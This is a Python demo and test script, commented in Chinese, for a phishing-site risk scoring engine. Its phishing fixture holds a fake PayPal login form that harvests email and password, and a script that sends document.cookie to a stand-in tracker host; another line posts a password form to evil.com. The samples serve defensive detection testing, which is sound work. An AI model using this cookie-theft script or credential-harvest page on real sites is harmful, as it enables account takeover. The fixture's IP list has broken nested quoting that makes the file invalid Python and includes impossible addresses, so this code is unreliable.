# ============================================================
# 评分引擎演示与测试脚本
# 展示如何使用多维规则打分系统
# ============================================================

import sys
from pathlib import Path

# 添加项目根目录到路径
sys.path.insert(0, str(Path(__file__).parent.parent.parent))

from core.scoring import (
    ScoringEngine,
    RiskAssessmentResult,
    calculate_risk_score,
    evaluate_single_url
)


# ============================================================
# 测试数据
# ============================================================

# 测试1：典型钓鱼网站
PHISHING_SAMPLE = {
    'url': 'http://paypa1-secure.com/login?redirect=https://paypal.com',
    'url_info': {
        'url': 'http://paypa1-secure.com/login?redirect=https://paypal.com',
        'domain': 'paypa1-secure.com',
        'scheme': 'http',
        'path': '/login',
        'port': 80,
    },
    'dns_record': {
        'domain': 'paypa1-secure.com',
        'ipv4_addresses': ['['192.168.1.100']', '['185.123.456.78']', '['185.123.456.79']', '['185.123.456.80']'],
        'cname_record': None,
        'ttl': 300,
        'country': 'US',
        'asn_number': 12345,
        'asn_name': 'Test Hosting Inc',
    },
    'whois_record': {
        'domain': 'paypa1-secure.com',
        'registrar': 'NameCheap Inc',
        'created_date': '2026-03-15',  # 5天前注册
        'updated_date': '2026-03-15',
        'expires_date': '2027-03-15',
        'name_servers': ['dns1.nameserver.com', 'dns2.nameserver.com'],
    },
    'ssl_record': {
        'domain': 'paypa1-secure.com',
        'ip_address': '192.168.1.100',
        'subject_cn': 'www.paypa1-secure.com',
        'issuer_cn': 'Self-Signed',
        'issuer_org': None,
        'self_signed': True,
        'is_valid': True,
        'is_expired': False,
        'valid_until': '2027-03-15',
    },
    'http_response': {
        'status_code': 200,
        'content_type': 'text/html',
        'headers': {'Content-Type': 'text/html'},
    },
    'html_content': '''
    <!DOCTYPE html>
    <html>
    <head>
        <title>PayPal - Login</title>
        <meta name="keywords" content="paypal, login, secure">
    </head>
    <body>
        <h1>Sign in to your PayPal account</h1>
        <form action="http://paypa1-secure.com/collect.php" method="POST">
            <input type="text" name="email" placeholder="Email">
            <input type="password" name="password" placeholder="Password">
            <input type="submit" value="Login">
        </form>
        <script>document.write('<img src="http://tracker.com/log.php?data=' + btoa(document.cookie) + '">');</script>
    </body>
    </html>
    ''',
    'page_content': {
        'title': 'PayPal - Login',
        'forms': [
            {
                'action': 'http://paypa1-secure.com/collect.php',
                'method': 'POST',
                'inputs': [
                    {'type': 'text', 'name': 'email'},
                    {'type': 'password', 'name': 'password'}
                ]
            }
        ],
        'scripts': [
            {'src': '', 'type': 'text/javascript'}
        ],
        'images': [],
        'iframes': [],
        'external_resources': ['http://tracker.com/log.php?data=xxx'],
    },
    'blacklists': {
        'local': [],
        'external': []
    }
}


# 测试2：正常网站
NORMAL_SAMPLE = {
    'url': 'https://www.google.com',
    'url_info': {
        'url': 'https://www.google.com',
        'domain': 'www.google.com',
        'scheme': 'https',
        'path': '/',
        'port': 443,
    },
    'dns_record': {
        'domain': 'www.google.com',
        'ipv4_addresses': ['142.250.185.78'],
        'cname_record': None,
        'ttl': 300,
        'country': 'US',
        'asn_number': 15169,
        'asn_name': 'Google LLC',
    },
    'whois_record': {
        'domain': 'google.com',
        'registrar': 'MarkMonitor Inc',
        'created_date': '1997-09-15',
        'updated_date': '2019-09-14',
        'expires_date': '2028-09-14',
        'name_servers': ['ns1.google.com', 'ns2.google.com'],
    },
    'ssl_record': {
        'domain': 'www.google.com',
        'ip_address': '142.250.185.78',
        'subject_cn': 'www.google.com',
        'issuer_cn': 'GTS CA 1C3',
        'issuer_org': 'Google Trust Services',
        'self_signed': False,
        'is_valid': True,
        'is_expired': False,
        'valid_until': '2026-05-07',
    },
    'http_response': {
        'status_code': 200,
        'content_type': 'text/html',
        'headers': {'Content-Type': 'text/html'},
    },
    'html_content': '''
    <!DOCTYPE html>
    <html>
    <head>
        <title>Google</title>
    </head>
    <body>
        <form action="/search" method="GET">
            <input type="text" name="q">
            <input type="submit" value="Google Search">
        </form>
    </body>
    </html>
    ''',
    'page_content': {
        'title': 'Google',
        'forms': [
            {
                'action': '/search',
                'method': 'GET',
                'inputs': [{'type': 'text', 'name': 'q'}]
            }
        ],
        'scripts': [],
        'images': [],
        'iframes': [],
        'external_resources': [],
    },
    'blacklists': {
        'local': [],
        'external': []
    }
}


# 测试3：可疑但不完全恶意的网站
SUSPICIOUS_SAMPLE = {
    'url': 'https://123.45.67.89/login',
    'url_info': {
        'url': 'https://123.45.67.89/login',
        'domain': '123.45.67.89',
        'scheme': 'https',
        'path': '/login',
        'port': 443,
    },
    'dns_record': {
        'domain': '123.45.67.89',
        'ipv4_addresses': ['123.45.67.89'],
        'cname_record': None,
        'ttl': 600,
        'country': 'RU',
        'asn_number': 12345,
        'asn_name': 'Unknown ISP',
    },
    'whois_record': {
        'domain': '123.45.67.89',
        'created_date': '2026-02-20',
        'expires_date': '2027-02-20',
        'name_servers': ['ns1.example.com', 'ns2.example.com'],
    },
    'ssl_record': {
        'domain': '123.45.67.89',
        'ip_address': '123.45.67.89',
        'subject_cn': '123.45.67.89',
        'issuer_cn': 'R3',
        'issuer_org': "Let's Encrypt",
        'self_signed': False,
        'is_valid': True,
        'is_expired': False,
    },
    'http_response': {
        'status_code': 200,
        'content_type': 'text/html',
    },
    'html_content': '''
    <!DOCTYPE html>
    <html>
    <head><title>Login</title></head>
    <body>
        <form action="/auth" method="POST">
            <input type="text" name="username">
            <input type="password" name="pwd">
            <input type="submit" value="Sign In">
        </form>
    </body>
    </html>
    ''',
    'page_content': {
        'title': 'Login',
        'forms': [{'action': '/auth', 'method': 'POST', 'inputs': []}],
        'scripts': [],
        'images': [],
        'iframes': [],
        'external_resources': [],
    },
    'blacklists': {
        'local': [],
        'external': []
    }
}


# ============================================================
# 演示函数
# ============================================================

def demo_phishing_detection():
    """演示：钓鱼网站检测"""
    print("\n" + "=" * 70)
    print("演示1: 钓鱼网站检测")
    print("=" * 70)

    engine = ScoringEngine(verbose=True)

    print("\n输入数据:")
    print(f"  URL: {PHISHING_SAMPLE['url']}")
    print(f"  域名: {PHISHING_SAMPLE['url_info']['domain']}")
    print(f"  SSL自签名: {PHISHING_SAMPLE['ssl_record']['self_signed']}")
    print(f"  注册时间: {PHISHING_SAMPLE['whois_record']['created_date']}")

    result = engine.calculate_risk_score(PHISHING_SAMPLE)

    print("\n评估结果:")
    print(f"  总分: {result.total_score}")
    print(f"  置信度: {result.confidence:.1%}")
    print(f"  风险等级: {result.risk_level}")
    print(f"  操作建议: {result.action}")
    print(f"  优先级: {result.priority}")

    print("\n得分明细:")
    print(f"  URL得分: {result.url_score}")
    print(f"  基础设施得分: {result.infra_score}")
    print(f"  HTML得分: {result.html_score}")

    print("\n命中规则:")
    for hit in result.hit_rules:
        print(f"  [{hit['severity']:6}] {hit['rule_name']:25} +{hit['score']:3}分")
        print(f"           描述: {hit['description']}")
        print(f"           证据: {hit['evidence'][:80]}...")

    print("\n" + result.to_summary())


def demo_normal_site():
    """演示：正常网站评估"""
    print("\n" + "=" * 70)
    print("演示2: 正常网站评估")
    print("=" * 70)

    engine = ScoringEngine(verbose=False)

    result = engine.calculate_risk_score(NORMAL_SAMPLE)

    print(f"\nURL: {NORMAL_SAMPLE['url']}")
    print(f"总分: {result.total_score}")
    print(f"置信度: {result.confidence:.1%}")
    print(f"风险等级: {result.risk_level}")
    print(f"操作建议: {result.action}")
    print(f"命中规则数: {len(result.hit_rules)}")


def demo_suspicious_site():
    """演示：可疑网站评估"""
    print("\n" + "=" * 70)
    print("演示3: 可疑网站评估")
    print("=" * 70)

    engine = ScoringEngine(verbose=False)

    result = engine.calculate_risk_score(SUSPICIOUS_SAMPLE)

    print(f"\nURL: {SUSPICIOUS_SAMPLE['url']}")
    print(f"总分: {result.total_score}")
    print(f"置信度: {result.confidence:.1%}")
    print(f"风险等级: {result.risk_level}")
    print(f"操作建议: {result.action}")
    print(f"命中规则数: {len(result.hit_rules)}")

    for hit in result.hit_rules:
        print(f"  [{hit['severity']:6}] {hit['rule_name']:25} +{hit['score']:3}分")


def demo_batch_evaluation():
    """演示：批量评估"""
    print("\n" + "=" * 70)
    print("演示4: 批量URL评估")
    print("=" * 70)

    engine = ScoringEngine(verbose=False)

    samples = [
        PHISHING_SAMPLE,
        NORMAL_SAMPLE,
        SUSPICIOUS_SAMPLE,
    ]

    results = engine.evaluate_batch(samples)

    print(f"\n批量评估完成，共 {len(results)} 个目标")
    print("-" * 70)

    for i, result in enumerate(results, 1):
        level_icon = {
            'High Risk': '[!]',
            'Suspicious': '[?]',
            'Low Risk': '[OK]'
        }.get(result.risk_level, '[?]')

        print(f"{i}. {level_icon} {result.target_url[:50]:50}")
        print(f"   总分: {result.total_score:3} | 等级: {result.risk_level:12} | 操作: {result.action}")
        print(f"   置信度: {result.confidence:.0%} | 优先级: {result.priority}/10")


def demo_rule_management():
    """演示：规则管理"""
    print("\n" + "=" * 70)
    print("演示5: 规则管理")
    print("=" * 70)

    engine = ScoringEngine(verbose=False)

    print("\n规则统计:")
    stats = engine.get_statistics()
    print(f"  总规则数: {stats['total_rules']}")
    print(f"  URL规则: {stats['rules_by_category']['URL']}")
    print(f"  基础设施规则: {stats['rules_by_category']['Infra']}")
    print(f"  HTML规则: {stats['rules_by_category']['HTML']}")

    print("\n阈值配置:")
    print(f"  高危阈值: > {stats['thresholds']['high_risk']}")
    print(f"  可疑阈值: >= {stats['thresholds']['suspicious']}")

    print("\n强规则列表:")
    strong_rules = engine.get_rules_by_category('URL')
    for rule in strong_rules[:5]:
        print(f"  - {rule['name']}: {rule['description'][:50]}...")


def demo_api_usage():
    """演示：API使用方式"""
    print("\n" + "=" * 70)
    print("演示6: API使用方式")
    print("=" * 70)

    # 方式1：直接使用评分引擎
    print("\n方式1: 直接使用 ScoringEngine")
    engine = ScoringEngine()
    result = engine.calculate_risk_score(PHISHING_SAMPLE)
    print(f"  结果: {result.risk_level} ({result.total_score}分)")

    # 方式2：使用便捷函数
    print("\n方式2: 使用 calculate_risk_score()")
    result = calculate_risk_score(PHISHING_SAMPLE)
    print(f"  结果: {result.risk_level} ({result.total_score}分)")

    # 方式3：使用关键字参数
    print("\n方式3: 使用 evaluate_single_url()")
    result = evaluate_single_url(
        url='https://example.com',
        ssl_record={'self_signed': True},
        html_content='<form action="http://evil.com"><input type="password"></form>'
    )
    print(f"  结果: {result.risk_level} ({result.total_score}分)")


def main():
    """主入口"""
    print("""
    ╔══════════════════════════════════════════════════════════════╗
    ║         恶意网站多维规则打分系统 - 演示与测试                  ║
    ╚══════════════════════════════════════════════════════════════╝

    本演示展示如何对不同类型的网站进行风险评估：
    1. 典型钓鱼网站（高风险）
    2. 正常网站（低风险）
    3. 可疑网站（需复核）
    4. 批量评估
    5. 规则管理
    6. API使用方式

    """)

    demos = [
        ("钓鱼网站检测", demo_phishing_detection),
        ("正常网站评估", demo_normal_site),
        ("可疑网站评估", demo_suspicious_site),
        ("批量URL评估", demo_batch_evaluation),
        ("规则管理", demo_rule_management),
        ("API使用方式", demo_api_usage),
    ]

    # 执行所有演示
    for i, (name, demo_func) in enumerate(demos, 1):
        try:
            demo_func()
        except Exception as e:
            print(f"\n演示 {i} 执行失败: {e}")
            import traceback
            traceback.print_exc()

    print("\n" + "=" * 70)
    print("所有演示完成！")
    print("=" * 70)


if __name__ == '__main__':
    main()
